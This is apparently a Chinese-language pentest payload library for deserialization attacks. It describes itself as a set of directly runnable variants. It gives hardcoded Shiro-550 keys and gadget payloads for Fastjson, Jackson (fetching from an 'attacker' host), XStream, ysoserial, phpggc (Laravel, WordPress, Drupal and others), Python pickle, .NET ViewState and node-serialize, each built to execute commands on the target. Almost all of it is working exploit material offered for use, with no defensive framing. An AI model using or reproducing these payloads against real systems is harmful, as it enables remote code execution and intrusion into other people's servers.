# payload 原文 · deserialization

> 来源：DJ 原包 deserialization.md，代码块原样搬入（9 块 / 32 行）。
> 用法：`payload形态库.md` 讲形态分类；本文件给**可直接跑的具体变体**。不要通读，按需 grep。


## 2.1 Shiro-550（硬编码 key — 一击必杀）

```text
kPH+bIxk5D2deZiIxcaaaA==
2AvVhdsgUs0FSA3SDFAdag==
3AvVhmFUsBEF2bEckfh0Vw==
4AvVhmFLUs0KTA3Kprsdag==
Z3VucwAAAAAAAAAAAAAAAA==
```


## 2.2 Fastjson autoType 利用

```json
{"a":{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"}}
```


## 2.3 Jackson CVE-2017-7525

```json
["org.springframework.context.support.ClassPathXmlApplicationContext", "http://attacker/spel.xml"]
```


## 2.4 XStream

```xml
<map>
  <entry>
    <jdk.nashorn.internal.objects.NativeString>
      <flags>0</flags>
      <value class="com.sun.xml.internal.bind.v2.runtime.unmarshaller.Base64Data">
        <dataHandler>
          <dataSource class="com.sun.xml.internal.ws.encoding.xml.XMLMessage$XmlDataSource">
            <is class="javax.crypto.CipherInputStream">
              ...
```


## 2.5 Java 原生反序列化（URLDNS 探测先行）

```python
# 用 ysoserial 生成
java -jar ysoserial.jar URLDNS "http://xxx.dnslog.cn" > urldns.bin
# base64 编码后放入 Cookie/header/body
```


## 3.1 PHP（phpggc）

```bash
phpggc Laravel/RCE1 "system" "id" --phar phar:///path
phpggc Monolog/RCE1 "system" "id"            # Symfony
phpggc ThinkPHP/RCE1 "system" "id"
phpggc WordPress/RCE1 "system" "id"
phpggc Drupal/RCE1 "system" "id"
```


## 3.2 Python pickle

```python
import pickle, os
class Exploit:
    def __reduce__(self):
        return (os.system, ('ping xxx.dnslog.cn',))
payload = pickle.dumps(Exploit())
# base64 后发送
```


## 3.3 .NET ViewState

```bash
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "cmd /c whoami" --path="/default.aspx" --apppath="/" --validationalg=SHA1 --validationkey=<key>
```


## 3.4 Node.js node-serialize

```json
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('ping xxx.dnslog.cn', function(e,r){}); }()"}
```
